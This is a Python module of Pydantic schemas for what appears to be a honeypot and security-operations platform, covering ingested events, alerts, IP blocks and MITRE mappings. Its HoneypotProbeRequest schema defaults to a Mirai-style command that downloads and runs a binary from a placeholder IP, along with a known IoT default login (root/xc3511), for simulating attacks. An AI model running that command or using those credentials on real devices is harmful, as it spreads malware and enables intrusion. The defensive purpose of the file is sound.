"""Pydantic schemas and domain models for events, alerts, containment, and reports."""

from __future__ import annotations

from typing import Any, Literal
from pydantic import BaseModel, Field


AlertStatus = Literal["open", "investigating", "resolved", "false_positive"]
SeverityLevel = Literal["critical", "high", "medium", "low"]


class EventIn(BaseModel):
    source_ip: str = Field(min_length=3, max_length=64)
    protocol: str = Field(default="unknown", max_length=32)
    event_type: str = Field(default="connection", max_length=64)
    failed_logins: int = Field(default=0, ge=0, le=100000)
    unique_ports: int = Field(default=1, ge=0, le=65535)
    shell_command: str = Field(default="", max_length=2000)
    payload_url: str = Field(default="", max_length=2000)
    sensor_name: str = Field(default="api-ingest", max_length=64)
    destination_port: int = Field(default=0, ge=0, le=65535)
    username: str = Field(default="", max_length=128)
    password: str = Field(default="", max_length=128)
    session_id: str = Field(default="", max_length=64)
    raw_payload: str = Field(default="", max_length=4000)
    timestamp: str | None = Field(default=None, max_length=64)


# Backwards-compatible alias
Event = EventIn


class BatchIngestRequest(BaseModel):
    events: list[EventIn] = Field(min_length=1, max_length=200)


class AlertUpdate(BaseModel):
    status: AlertStatus | None = None
    assigned_to: str | None = Field(default=None, max_length=64)
    notes: str | None = Field(default=None, max_length=2000)
    analyst_verdict: str | None = Field(default=None, max_length=256)


class BulkAlertUpdate(BaseModel):
    alert_ids: list[int] = Field(min_length=1, max_length=200)
    status: AlertStatus
    assigned_to: str | None = Field(default=None, max_length=64)
    notes: str | None = Field(default=None, max_length=2000)


class BlockIPRequest(BaseModel):
    ip: str = Field(min_length=3, max_length=64)
    reason: str = Field(default="Malicious honeypot activity", max_length=500)
    risk_score: int = Field(default=80, ge=0, le=100)
    duration_hours: int | None = Field(default=None, ge=1, le=8760)
    blocked_by: str = Field(default="soc-analyst", max_length=64)


class HoneypotProbeRequest(BaseModel):
    protocol: Literal["telnet", "ssh", "http", "mqtt"] = "telnet"
    username: str = Field(default="root", max_length=64)
    password: str = Field(default="xc3511", max_length=64)
    command: str = Field(
        default="wget http://198.51.100.77/bins/mirai.arm7 -O /tmp/m && chmod +x /tmp/m && /tmp/m",
        max_length=1000,
    )
    path: str = Field(default="/cgi-bin/luci", max_length=256)


class MitreInfo(BaseModel):
    tactic: str
    technique_id: str
    technique_name: str = ""
    subtechnique_id: str = ""
    description: str = ""
    url: str = ""


class EventIngestOut(BaseModel):
    id: int
    alert_id: int | None = None
    timestamp: str
    source_ip: str
    attack_type: str
    confidence: float
    risk_score: int
    severity: str
    mitre: dict[str, Any]
    iocs: dict[str, Any]
    summary: str
    recommended_actions: list[str]
    blocked: bool = False
